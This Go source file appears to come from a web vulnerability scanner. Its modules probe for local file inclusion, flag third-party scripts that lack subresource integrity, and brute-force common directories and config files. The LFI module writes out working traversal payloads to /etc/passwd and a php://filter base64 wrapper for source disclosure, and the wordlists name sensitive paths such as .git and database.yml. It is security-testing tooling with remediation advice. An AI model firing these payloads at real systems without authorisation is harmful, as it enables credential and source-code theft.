package vuln

// Tier-2 pack part 1 (v4 F3, plan V4-20): LFI wrappers, missing SRI on
// third-party scripts, and directory brute with status/size taxonomy.
// (file_upload and sse_injection remain the Phase F tail: upload needs the
// multipart client extension, SSE needs EventSource endpoint semantics -
// both deferred rather than shipped half-tested.)

import (
	"context"
	"encoding/base64"
	"fmt"
	"regexp"
	"strings"
	"time"

	"github.com/IloveSinigang666/zerqon/internal/brain"
	"github.com/IloveSinigang666/zerqon/internal/core"
	"github.com/IloveSinigang666/zerqon/internal/detection"
)

// detectionSimilarity routes through the pipeline's similarity (one
// normalization for the soft-404 taxonomy everywhere).
func detectionSimilarity(a, b string) float64 { return detection.Similarity(a, b) }

// ---- LFI wrappers (php_webshell core) ----

// LFIWrappers probes file-inclusion parameters with traversal and PHP
// wrapper payloads; the passwd signature and base64-wrapped source are the
// two deterministic confirmations.
type LFIWrappers struct{}

func (LFIWrappers) Name() string       { return "lfi" }
func (LFIWrappers) MinMode() core.Mode { return core.ModeActive }

var fileParamRe = regexp.MustCompile(`(?i)^(file|path|page|include|inc|template|view|doc|document|read|load|lang|dir|download|show|render)$`)

var lfiPayloads = []struct {
	payload   string
	signature string
	kind      string
	note      string
}{
	{"../../../../../../etc/passwd", "root:x:0:0:", "lfi-passwd", "/etc/passwd read via traversal"},
	{"....//....//....//....//etc/passwd", "root:x:0:0:", "lfi-passwd", "/etc/passwd read via stripped-traversal (filters that strip ../ once)"},
	{"php://filter/convert.base64-encode/resource=index.php", "php://filter", "lfi-wrapper", "PHP filter wrapper accepted (source disclosure channel)"},
}

func (LFIWrappers) Run(ctx context.Context, mc *core.ModuleContext) error {
	type target struct{ u, name string }
	var targets []target
	for u, names := range mc.Shared.Params() {
		if staticTargetRe.MatchString(u) {
			continue
		}
		for _, n := range names {
			if fileParamRe.MatchString(n) {
				targets = append(targets, target{u: u, name: n})
			}
		}
	}
	if len(targets) == 0 {
		return nil
	}
	brain.Reason(mc, "hypothesis", fmt.Sprintf("lfi: %d file-shaped parameter(s) x %d wrapper payloads", len(targets), len(lfiPayloads)))

	for _, t := range targets {
		for _, p := range lfiPayloads {
			if !mc.CanRequest(ctx) {
				return nil
			}
			u2 := setParam(t.u, t.name, p.payload)
			resp, err := mc.FetchScoped(ctx, u2)
			if err != nil {
				continue
			}
			hit := false
			why := ""
			switch {
			case p.signature == "root:x:0:0:" && strings.Contains(resp.Body, "root:x:0:0:"):
				hit, why = true, "the passwd file content is in the response"
			case p.signature == "root:x:0:0:" && looksBase64WithSignature(resp.Body, "root:x:0:0:"):
				hit, why = true, "the response carries base64 content that decodes to passwd (wrapper output)"
			case p.signature == "php://filter" && wrapperEchoed(resp.Body):
				hit, why = true, "the wrapper string echoes in the response - the filter path was processed, not rejected"
			case p.signature == "php://filter" && looksBase64WithSignature(resp.Body, "<?php"):
				hit, why = true, "base64 content decodes to PHP source - the filter wrapper disclosed the file"
			}
			if !hit {
				continue
			}
			brain.Reason(mc, "conclusion", fmt.Sprintf("lfi: %s %q - %s", t.u, t.name, why))
			if err := mc.AddFinding(ctx, &core.Candidate{
				Title:       fmt.Sprintf("Local file inclusion via %s (%s)", t.name, p.note),
				Severity:    core.SevCritical,
				Asset:       t.u, URL: t.u, Kind: p.kind,
				Description: fmt.Sprintf("The %s parameter accepted the payload %q and %s. File inclusion leads to source disclosure (php://filter), credential theft (/etc/passwd, app configs) and, with log poisoning or uploaded-file control, remote code execution.", t.name, p.payload, why),
				Remediation: "Allowlist include targets (never concatenate user input into file paths); disable allow_url_include; drop PHP wrapper support for user input.",
				Prior:       0.8, Deterministic: true,
				Baseline: &core.Probe{Status: 200, Body: ""},
				Payload:  &core.Probe{Status: resp.Status, Headers: resp.Headers, Body: resp.Body},
				Resend: func(rctx context.Context) (*core.Probe, error) {
					return mc.FetchScoped(rctx, setParam(t.u, t.name, p.payload))
				},
				Reasoning: []string{
					"observation: " + why,
					"conclusion: file inclusion confirmed - " + p.kind,
				},
			}); err != nil {
				return err
			}
			return nil
		}
	}
	return nil
}

// looksBase64WithSignature finds a base64 blob whose decode carries the
// needle - the php://filter convert.base64-encode output shape. Needles:
// the passwd signature (credential read) and "<?php" (source disclosure).
func looksBase64WithSignature(body, needle string) bool {
	for _, tok := range strings.Fields(body) {
		tok = strings.Trim(tok, `"',`)
		if len(tok) < 20 || !isBase64ish(tok) {
			continue
		}
		decoded := ""
		if d, err := base64.StdEncoding.DecodeString(tok); err == nil {
			decoded = string(d)
		} else if d, err := base64.RawURLEncoding.DecodeString(tok); err == nil {
			decoded = string(d)
		}
		if strings.Contains(decoded, needle) {
			return true
		}
	}
	return false
}

func isBase64ish(s string) bool {
	for _, c := range s {
		ok := (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '-' || c == '_' || c == '='
		if !ok {
			return false
		}
	}
	return true
}

// wrapperEchoed: the wrapper string reflected means the filter path was
// processed (a hardened server rejects the scheme outright).
func wrapperEchoed(body string) bool {
	return strings.Contains(body, "php://filter")
}

// ---- supply-chain JS: third-party scripts without SRI ----

// SRICheck flags third-party <script src> tags missing the integrity
// attribute: a compromised CDN serves malicious JavaScript to every visitor.
type SRICheck struct{}

func (SRICheck) Name() string       { return "supply_chain_js" }
func (SRICheck) MinMode() core.Mode { return core.ModeSafe }

var scriptSrcRe = regexp.MustCompile(`(?i)<script[^>]+src=["']([^"']+)["'][^>]*>`)
var integrityRe = regexp.MustCompile(`(?i)integrity=`)

func (SRICheck) Run(ctx context.Context, mc *core.ModuleContext) error {
	base, err := core.BaseURL(mc.Settings.Target)
	if err != nil {
		return err
	}
	if !mc.CanRequest(ctx) {
		return nil
	}
	resp, err := mc.FetchScoped(ctx, base)
	if err != nil {
		return nil
	}
	targetHost := hostOfProbe(base)
	missing := []string{}
	for _, m := range scriptSrcRe.FindAllStringSubmatch(resp.Body, -1) {
		src := m[1]
		tag := m[0]
		absolute := src
		if strings.HasPrefix(src, "//") {
			absolute = "https:" + src
		} else if strings.HasPrefix(src, "/") || !strings.Contains(src, "://") {
			continue // same-origin: SRI is not the control here
		}
		if targetHost != "" && strings.Contains(absolute, targetHost) {
			continue // same host: first-party script
		}
		if integrityRe.MatchString(tag) {
			continue
		}
		missing = append(missing, src)
	}
	if len(missing) == 0 {
		return nil
	}
	brain.Reason(mc, "conclusion", fmt.Sprintf("supply_chain_js: %d third-party script(s) without an integrity attribute on %s", len(missing), base))
	if err := mc.AddFinding(ctx, &core.Candidate{
		Title:       fmt.Sprintf("Third-party scripts without SRI (%d) - supply-chain surface", len(missing)),
		Severity:    core.SevMedium,
		Asset:       "/", URL: base, Kind: "sri-missing",
		Description: fmt.Sprintf("%d third-party script(s) load WITHOUT a subresource-integrity attribute: %s. A compromised or hostile CDN (or any TLS-breaking position) serves modified JavaScript that runs with your origin's full authority - the supply chain IS the attack surface.", len(missing), strings.Join(missing, ", ")),
		Remediation: "Pin every third-party script with an integrity attribute; self-host critical dependencies; use CSP to restrict script origins.",
		Prior:       0.65, Deterministic: true,
		Baseline: &core.Probe{Status: 200, Body: ""},
		Payload:  &core.Probe{Status: resp.Status, Headers: resp.Headers, Body: strings.Join(missing, "\n")},
		Reasoning: []string{
			"observation: third-party script tags without integrity= in the page",
			"conclusion: supply-chain surface open",
		},
	}); err != nil {
		return err
	}
	return nil
}

func hostOfProbe(rawURL string) string {
	u := strings.TrimPrefix(strings.TrimPrefix(rawURL, "https://"), "http://")
	if i := strings.IndexAny(u, "/?#"); i >= 0 {
		return u[:i]
	}
	return u
}

// ---- directory brute with status/size taxonomy ----

// DirectoryBruteforce walks a directory-shaped wordlist with a REAL
// taxonomy: 200-with-unique-content = exists, 403 = exists-but-forbidden,
// baseline-identical = soft-404 (nothing). One recursion level: found
// directories get their common files probed too.
type DirectoryBruteforce struct {
	MaxPaths int // request cap (default 80)
}

func (DirectoryBruteforce) Name() string       { return "directory_bruteforce" }
func (DirectoryBruteforce) MinMode() core.Mode { return core.ModeActive }

var dirWords = []string{
	"admin", "administrator", "backup", "backups", "api", "api/v2", "config",
	"configs", "dashboard", "db", "debug", "dev", "docs", "ftp", "git",
	"internal", "jenkins", "logs", "mail", "manage", "manager", "old",
	"phpmyadmin", "private", "server-status", "staging", "staff", "temp",
	"test", "tmp", "uploads", "wp-admin", "wp-content", ".git", ".svn",
}

var dirCommonFiles = []string{"config.php", "web.config", ".htaccess", "settings.py", "database.yml", "index.bak"}

func (DirectoryBruteforce) Run(ctx context.Context, mc *core.ModuleContext) error {
	base, err := core.BaseURL(mc.Settings.Target)
	if err != nil {
		return err
	}
	max := mc.Settings.MaxRequests
	if max <= 0 || max > 200 {
		max = 80
	}
	// the 404 baseline: what "nothing here" looks like on this target
	missing, err := mc.FetchScoped(ctx, base+"/zq-missing-probe-"+fmt.Sprint(time.Now().UnixNano()%100000))
	if err != nil {
		return nil
	}
	missingBody := missing.Body
	missingLen := len(missingBody)

	found := []string{}
	forbidden := []string{}
	for _, w := range dirWords {
		if !mc.CanRequest(ctx) {
			return nil
		}
		if max <= 0 {
			break
		}
		max--
		u := strings.TrimRight(base, "/") + "/" + w
		resp, err := mc.FetchScoped(ctx, u)
		if err != nil {
			continue
		}
		switch {
		case resp.Status == 200 && detectionSimilarity(missingBody, resp.Body) < 0.9 && len(resp.Body) != missingLen:
			found = append(found, w)
			// one recursion level: common files under a found directory
			for _, f := range dirCommonFiles {
				if max <= 0 || !mc.CanRequest(ctx) {
					break
				}
				max--
				fu := u + "/" + f
				fresp, ferr := mc.FetchScoped(ctx, fu)
				if ferr != nil {
					continue
				}
				if fresp.Status == 200 && detectionSimilarity(missingBody, fresp.Body) < 0.9 {
					if err := mc.AddFinding(ctx, &core.Candidate{
						Title:       fmt.Sprintf("Exposed file: /%s/%s", w, f),
						Severity:    core.SevMedium,
						Asset:       "/" + w + "/" + f, URL: fu, Kind: "exposed-file",
						Description: fmt.Sprintf("The path /%s/%s is served with unique content (distinct from this target's 404 shape). Config/backup files under discoverable directories are a direct credential/config-read.", w, f),
						Remediation: "Remove the file from the web root or deny access at the web server.",
						Prior:       0.7, Deterministic: true,
						Baseline: &core.Probe{Status: missing.Status, Body: missingBody},
						Payload:  &core.Probe{Status: fresp.Status, Headers: fresp.Headers, Body: fresp.Body},
					}); err != nil {
						return err
					}
				}
			}
		case resp.Status == 403:
			forbidden = append(forbidden, w)
		}
	}
	if len(found) == 0 && len(forbidden) == 0 {
		return nil
	}
	brain.Reason(mc, "conclusion", fmt.Sprintf("directory_bruteforce: %d live director(ies), %d forbidden - taxonomy: 200-unique vs 403 vs soft-404 baseline", len(found), len(forbidden)))
	if len(forbidden) > 0 {
		if err := mc.AddFinding(ctx, &core.Candidate{
			Title:       fmt.Sprintf("Forbidden directories reveal structure (%d)", len(forbidden)),
			Severity:    core.SevLow,
			Asset:       "/", URL: base, Kind: "dir-forbidden",
			Description: fmt.Sprintf("Directories %v answer 403 (exist but are access-controlled). The NAMES leak: they describe the application's layout and point enumeration at the interesting paths. 403 is not exposure of content, but it is exposure of structure.", forbidden),
			Remediation: "Return the same 404 shape for missing AND forbidden paths (do not reveal existence); move sensitive tooling off the web root.",
			Prior:       0.5, Deterministic: true,
			Baseline: &core.Probe{Status: missing.Status, Body: missingBody},
			Payload: &core.Probe{Status: 403, Body: strings.Join(forbidden, "\n")},
		}); err != nil {
			return err
		}
	}
	return nil
}
